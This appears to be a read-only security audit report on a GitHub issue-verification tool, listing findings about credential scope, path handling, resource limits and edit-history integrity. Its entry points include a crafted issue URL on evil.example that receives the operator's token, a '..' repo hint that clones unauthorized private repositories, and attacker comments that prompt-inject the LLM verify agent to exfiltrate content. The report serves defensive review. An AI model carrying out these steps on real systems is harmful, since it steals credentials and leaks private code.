# SG-4 (Verify mode) — LOG trace results

Class group: race conditions, cache isolation, credential scope, resource exhaustion,
prototype pollution (n/a, Python), crypto, integer overflow.
Mode: READ-ONLY (no code executed). Scope exclusions honoured.

Files read in full: verify.py, _github_verify.py, _body_reconstruct.py, verify_extract.py,
verify_resolve.py, verify_refs.py, verify_runner.py, verify_post.py, clone.py, _url.py,
issues_remote_report.py, _github.py (api_base/parse_owner_repo), build_settings.py,
auth.py (resolve_verify), audit.py (_serialize/_open_append), verify_disposition.schema.json.

## Disposition table

| Input | Disposition | Detail |
|---|---|---|
| #10 issue URLs (host/owner/repo/number) | **CANDIDATE** (LOG-S4-01) | verify.py:188-197 → _github_verify.py:591-599 / _github.py:24-32 — `scan_token` Bearer sent to the host named in the issue URL; no check against `config.github.host`. CWE-522. Also **CROSS-CLASS** (NAV): owner/repo segments of `..` flow into `issues_remote_report.py:209-238` (`sparse_path` / `owner_dir = workdir / "../x"` escapes tempdir) and into REST path at `_github_verify.py:246,285,348,554,578` (no segment validation in `parse_issue_url`, _github_verify.py:150-182). |
| #11 `--commit` | SAFE | `_COMMIT_SHA_RE` `^[0-9a-f]{7,40}$` clone.py:28,205 before any argv. No LOG sink. |
| #12 `--scratch-dir` | SAFE | Operator path; run_dir containment verify.py:751-764. Note (not a finding, operator-only): `run_id` = `<repo>-<scan_short>-<ts to the second>` (verify.py:767-779) with `mkdir(exist_ok=True)` (verify.py:301) — two concurrent runs against the same repo/scan in the same second share run_dir; `shallow_clone` then "reuses existing clone" (clone.py:83-86) and both runs write the same `out/iter-1/verify_disposition.json`. Not attacker-triggerable (operator controls concurrency) → Gate 2a eliminated. |
| #13 `--no-post` / `--no-reopen` | SAFE (LOG) | Operator flags. Code smell: `_emit_verify_dispositions` (verify.py:419-429) records RESOLVED/REOPENED finding transitions even when `--no-post`, `--no-reopen`, or the post failed (`failed_finding_ids`) — audit stream diverges from GitHub state. Operator-controlled → Gate 2a eliminated; noted for report. |
| #36 issue body / state | SAFE (LOG) / DESIGN-INTENT | Markers regex-bound (verify_extract.py:77-145); `state != "closed"` skip (verify.py:508). Marker authenticity is accepted risk VULN-005/006 (verify_resolve.py:218-232). GitHub caps body size; no LOG sink. |
| #37 userContentEdits → original_body | **CANDIDATE** (LOG-S4-04) | Resource-bound truncation + null-diff skip let an editor choose which snapshot is "oldest": `userContentEdits(first: 100)` (_github_verify.py:410,426), cumulative budget `break` (_github_verify.py:522-531), `diff is None → continue` (_github_verify.py:503-504) → `reconstruct_original` returns attacker's snapshot (_body_reconstruct.py:75-92). CWE-345. Also **CROSS-CLASS** (INJ, content spoofing): attacker-chosen snapshot reposted verbatim under bot identity as "original issue context" archival comment (verify_post.py:167-170). |
| #38 markers (vulnfix_key / finding_id / results_dir) | SAFE (LOG) / DESIGN-INTENT | results_dir regex + forbidden tokens (G6, verify_extract.py:88-95,136-140). Accepted risk VULN-005/006. Observation: two issues carrying the same `finding_id` collapse in `by_finding` dict (verify.py:1104) and set-based count check (verify.py:1076-1078) — one issue silently gets no verdict; requires operator to list both URLs → folded into accepted-risk. |
| #39 comments (body/author) | SAFE (resource) + CROSS-CLASS | Bounded: 20 pages × 100, 5 MB cumulative (_github_verify.py:268-330, config-overridable). Feeds LLM steering of #45 (LOG-S4-03). **CROSS-CLASS** (INJ, CWE-1427 prompt injection) → verify skill session K2 verify_runner.py:266-279 (Write/Edit/Agent, `setting_sources` incl. project). |
| #40 events (close timestamps) | SAFE | Pages capped (_github_verify.py:333-381); only selects narrative window (verify_extract.py:181-237). No LOG sink. |
| #41 preflight LLM output (repo_hint etc.) | → #42 | Unvalidated `repo_hint` (verify_refs.py:164-199) reaches `resolve_repo_hint` / `clone_additional_repo`; see LOG-S4-02a/02b. |
| #42 repo hint | **CANDIDATE** ×2 (LOG-S4-02a, LOG-S4-02b) | (a) token path-prefix scoping bypass via dot-segments: `_path_is_authorized` string-prefix on un-normalised path (_url.py:51-77). (b) token scoping bypassed wholesale by ambient git credentials — `git@host:` / `ssh://` hints allowed (verify_resolve.py:46,56-58,89-93) and `credential.helper`/`GIT_ASKPASS` deliberately preserved (clone.py:91-96). CWE-441/CWE-863. |
| #43 additional repo content | CROSS-CLASS | INJ (prompt injection into K2 verify session, verify.py:823 → verify_runner.py:295). No LOG sink. |
| #44 target repo content | CROSS-CLASS | INJ/AB1 (verify_runner.py:278 `setting_sources` + untrusted content). No LOG sink. |
| #45 verify disposition JSON | **CANDIDATE** (LOG-S4-03) | Duplicate `finding_id` entries pass the set-equality count check (verify.py:1076-1078); `_post_dispositions` iterates every entry (verify.py:1107-1165) → N comments + N reopens + N contradictory audit transitions. Schema has no `maxItems` / `uniqueItems` / `maxLength` (verify_disposition.schema.json dispositions / issue_comment). CWE-770/CWE-400. `rationale` → audit is json.dumps + redact (audit.py:350-353) → SAFE for log injection. |
| AB2 | **CANDIDATE** = LOG-S4-01 | Same as #10/G9. |
| G2 host allowlist | Feeds LOG-S4-02b | Exact-host set OK, but `git@`/`ssh://` shapes on allowed hosts ride ambient SSH credentials; allowed set always contains the issue host (verify.py:909). |
| G6 results-dir marker | SAFE | Anchored regex + `..`/`/`/`\` rejection (verify_extract.py:88-95,136-140). |
| G9 | **CANDIDATE** = LOG-S4-01 | |

Crypto: only `hashlib.sha256` for dir-name fallback (verify.py:1061) — non-security use, SAFE. TLS: `resolve_verify` returns CA path or True (auth.py:53-58); `NODE_TLS_REJECT_UNAUTHORIZED=""` blanks rather than disables (build_settings.py:135) — SAFE. Integer overflow / prototype pollution: n/a (Python). Absent-input analysis: `scan_token` missing → exit 3 (verify.py:174-180, fail closed); `allowed_token_path_prefixes` empty → no token attached (_url.py:116-119, fail closed) — but see LOG-S4-02b; `ssl_cert_path` absent → verify=True (fail closed).

---

## Candidates

#### [LOG-S4-01] Verify-mode sends operator `scan_token` to any host named in the issue URL
- **Input**: #10 CLI issue URL host (also AB2, G9)
- **Class**: CWE-522 Insufficiently Protected Credentials (credential scope) / CWE-918
- **Severity**: Medium (op-cli input; High if the verify CLI is wrapped by a queue fed with externally supplied issue URLs — threat model E5)
- **Location**: verify.py:188-197, 306-314; _github_verify.py:115-121, 246, 591-599; _github.py:30-32; clone.py:98-103
- **Gate 0**: Not intended — `config.github.host` exists precisely to scope the token (publish/report paths use it, issues_remote_report.py:211-213); verify ignores it.
- **Gate 1**: `run_verify` called from `__main__.py` `--mode=verify` (production). `make_client(scan_token)` verify.py:197, `clone_target_repo(..., github_host=host)` verify.py:307-314.
- **Gate 2a**: Host comes straight from the CLI URL (`ghv.issue_host`, _github_verify.py:185-191). Only check is that all URLs share one host (verify.py:188-193). Attacker = whoever feeds issue URLs (E5).
- **Gate 2b**: None. `api_base(host)` → `https://{host}/api/v3` for any non-github.com host (_github.py:30-32); `inject_token(..., expected_host=host)` matches trivially because expected_host IS the attacker host (clone.py:98-103, _url.py:114). Also a github.com URL while operator's token is a GHE token (or vice-versa) leaks the token cross-tenant to api.github.com.
- **Gate 3**: Attacker receives the operator's GitHub scan token in `Authorization: Bearer` on the first GET (`/api/v3/repos/<o>/<r>/issues/<n>`) and as basic-auth in the git clone. Supplying a URL does not otherwise grant the token.
- **Entry Point**: `python -m agent --mode=verify https://evil.example/o/r/issues/1`
- **Data Flow**: __main__.py:109 targets → verify.py:166 parse_issue_url → verify.py:188 issue_host → verify.py:197 make_client(scan_token) → verify.py:199 _fetch_all_issues → _github_verify.py:246 `f"{api_base(host)}/repos/..."` → httpx request with Bearer (_github_verify.py:117,209); and verify.py:306-313 → verify_resolve.py:188 shallow_clone → clone.py:98 inject_token(host) → clone.py:118 git clone `https://x-access-token:<token>@evil.example/o/r.git`.
- **Root Cause**: Token host binding derives from the untrusted URL instead of configured `config.github.host`.
- **Exploitability**: Single run with one crafted URL; no interaction.

#### [LOG-S4-02a] Additional-repo token path-prefix scoping bypassed with dot-segments
- **Input**: #42 repo_hint (from #39 comment via #41 LLM extraction)
- **Class**: CWE-441 Confused Deputy / CWE-863 (credential scope)
- **Severity**: Medium (precondition: operator configured `repo_aliases` or `token_path_prefixes`; exfil of cloned content needs LLM steering)
- **Location**: _url.py:51-77 (`_normalize_repo_path` / `_path_is_authorized`), _url.py:116-119
- **Gate 0**: Not intended — docstring says "a same-host but attacker-chosen owner never receives the operator's token" (_url.py:98-102).
- **Gate 1**: verify.py:352 `_preflight_clone_requests` → verify.py:901 `_process_clone_request` → verify.py:1012 `clone_additional_repo` → verify_resolve.py:148 `shallow_clone(..., allowed_token_path_prefixes=...)` → clone.py:98 `inject_token`. Production.
- **Gate 2a**: Any GitHub user who can comment on the issue writes `see https://<issue-host>/acme/../victim-org/private-repo`; extractor copies `repo_hint` verbatim (verify_refs.py:97, 182). Host = issue host is always allowed (verify.py:909).
- **Gate 2b**: `resolve_repo_hint` only checks host (verify_resolve.py:89-93). `_normalize_repo_path` strips slashes/.git only; `"acme/../victim-org/private-repo".startswith("acme/")` → True. Git's HTTP transport (libcurl) squashes `/../` dot-segments by default, so the request goes to `/victim-org/private-repo`. No normalisation (`posixpath.normpath`) or `..` rejection anywhere on the path.
- **Gate 3**: Operator's scan_token authenticates a clone of an arbitrary private repo on that host that the token can read but the operator did not authorize; content lands in `additional_repos` (verify.py:1032) and is handed to the verify agent (verify.py:823), whose `issue_comment` is posted to the attacker-visible issue (verify_post.py:150-157).
- **Entry Point**: issue comment → `--mode=verify` preflight.
- **Data Flow**: comment body (_github_verify.py:299) → verify.py:947 preflight text → verify_refs.py:145 LLM → verify_refs.py:182 repo_hint → verify.py:1001 resolve_repo_hint (returns as-is) → verify.py:1012 clone_additional_repo → clone.py:98 inject_token → _url.py:75 prefix check passes → clone.py:118 git clone with token.
- **Root Cause**: Authorization check on a raw, un-normalised URL path string.
- **Exploitability**: One comment; needs extractor to echo the URL (it is instructed to copy verbatim).

#### [LOG-S4-02b] Additional-repo token scoping bypassed by ambient git credentials (SSH keys / credential.helper)
- **Input**: #42 repo_hint (`git@<allowed-host>:victim/private.git`, `ssh://...`, or https hint outside prefixes)
- **Class**: CWE-441 Confused Deputy / CWE-863 (credential scope)
- **Severity**: Medium (depends on host having SSH keys/agent or a git credential helper — the code explicitly keeps them, clone.py:91-96)
- **Location**: clone.py:91-96, 118-123; verify_resolve.py:46, 56-58, 89-93; _url.py:108-109
- **Gate 0**: Not intended — `allowed_token_path_prefixes=()` is meant to "attach no token at all" (verify_resolve.py:140-144), but only the injected token is withheld; git still authenticates with ambient operator credentials.
- **Gate 1**: Same chain as 02a (production).
- **Gate 2a**: Commenter-controlled hint (as 02a). `_URL_LIKE_RE` explicitly accepts `git@host:` and `ssh://` (verify_resolve.py:46) and `_hint_host` parses them (56-58); host = issue host is allowed.
- **Gate 2b**: `inject_token` skips non-http(s) (_url.py:108-109) — fine — but `env = os.environ.copy()` with only `GIT_TERMINAL_PROMPT=0` (clone.py:95-96) leaves SSH agent/keys, `GIT_ASKPASS`, and `credential.helper` (osxkeychain / gh / store) active. For https hints outside the prefixes, a 401 triggers the credential helper non-interactively. No `-c credential.helper=` / `GIT_SSH_COMMAND` / `GIT_CONFIG_NOSYSTEM` hardening.
- **Gate 3**: Clone of any private repo the operator's ambient identity can read on an allowed host, fed to the verify agent and exfiltrable through the posted verdict comment — the exact outcome token path-scoping was built to prevent.
- **Data Flow**: as 02a → clone.py:118 `git clone -- git@host:victim/private.git` with inherited env.
- **Root Cause**: Credential scoping enforced only on the explicitly injected token, not on git's ambient credential sources.
- **Exploitability**: One comment; deployment-dependent (dev hosts/CI runners commonly have SSH keys or gh helper).

#### [LOG-S4-03] Duplicate disposition entries bypass the per-finding count check → unbounded GitHub mutations
- **Input**: #45 disposition JSON (LLM-derived, steerable via #39/#43/#44)
- **Class**: CWE-770 Allocation of Resources Without Limits / business-invariant violation (one verdict per issue)
- **Severity**: Low (requires prompt-injection steering of verify agent; impact = comment flood, contradictory reopen/audit, token rate-limit exhaustion)
- **Location**: verify.py:1076-1078 (`got_ids = {…}` set), verify.py:1107-1165, verify.py:683-727; verify_disposition.schema.json (no `maxItems`/`uniqueItems` on `dispositions`, no `maxLength` on `issue_comment`)
- **Gate 0**: Not intended — `_verify_entry_count` docstring: "exactly one entry per fixed ID".
- **Gate 1**: run_verify → verify.py:387 / 404 / 420 — production.
- **Gate 2a**: Disposition written by LLM that reads attacker-authored comments.md / repo content.
- **Gate 2b**: Set equality collapses duplicates; schema doesn't enforce uniqueness or size. No per-issue dedupe in `_post_dispositions`.
- **Gate 3**: N bot-identity comments + N reopen PATCHes per issue and N contradictory verify_decision/finding transitions (e.g. REOPENED then RESOLVED, last write wins in audit consumers) — beyond the single steerable verdict accepted as residual risk (VULN-008). Can exhaust GitHub secondary rate limits on the operator token.
- **Data Flow**: comments.md → verify_runner.py:295 agent → out/iter-1/verify_disposition.json → verify_runner.py:196-234 schema-validate → verify.py:1076 set check passes → verify.py:1107 loop → verify_post.py:150 post_comment / :192 reopen_issue; verify.py:683 audit loop.
- **Root Cause**: Uniqueness/size invariant checked with set semantics while mutations iterate the list.

#### [LOG-S4-04] Edit-history reconstruction can be steered to an editor-chosen snapshot (bounds/null-skip)
- **Input**: #37 userContentEdits
- **Class**: CWE-345 Insufficient Verification of Data Authenticity (integrity-check bypass via resource bounds)
- **Severity**: Low (issue-body editors = author/write collaborators; marker authenticity already an accepted risk, verify_resolve.py:218-232)
- **Location**: _github_verify.py:410/426 (`first: 100`), 503-504 (`diff is None → continue`), 522-531 (cumulative-budget `break`); _body_reconstruct.py:74-92
- **Gate 0**: Not intended — module promises "We never trust markers extracted from a tampered body" (verify_extract.py:9-10).
- **Gate 1**: verify.py:519-562 — production.
- **Gate 2a**: Body editor controls edit count/size and can delete a revision from GitHub's edit history (its `diff` becomes null).
- **Gate 2b**: Oldest snapshot selection only considers edits that survived the 100-node window, the 5 MB budget, and null-skip; any of >100 edits, ~25 × 200 KB edits, or deleting the original revision leaves an attacker-authored snapshot as "oldest". No fail-closed when the budget/page cap truncates history.
- **Gate 3**: Attacker-chosen markers (results_dir / finding_id) drive report selection and verdict, and the attacker's text is reposted by the bot as the "original" body (verify_post.py:167-170) — defeating the tamper-reconstruction control. Largely overlaps accepted risk VULN-005/006; retained for Phase 2b to rule on.
- **Data Flow**: GraphQL nodes → _github_verify.py:499-539 → verify.py:556 reconstruct_original → verify.py:576 extract_markers → verify.py:322-328 stage_report / verify.py:1150-1152 archival post.
- **Root Cause**: Resource bounds silently drop the very records the integrity control depends on (fail-open truncation).

## Cross-class flags
- CROSS-CLASS (#10, issues_remote_report.py:209-238 & _github_verify.py:246, NAV — `..` owner/repo segments from issue URL escape sparse-checkout workdir / alter REST path)
- CROSS-CLASS (#37, verify_post.py:167-170, INJ — attacker-chosen body reposted under bot identity)
- CROSS-CLASS (#39/#43/#44, verify_runner.py:266-279, INJ — prompt injection into Write/Edit/Agent session with `setting_sources` incl. project)
- CROSS-CLASS (K13, verify_resolve.py:252 `shutil.copytree` default follows symlinks from reports checkout, NAV — CWE-59)
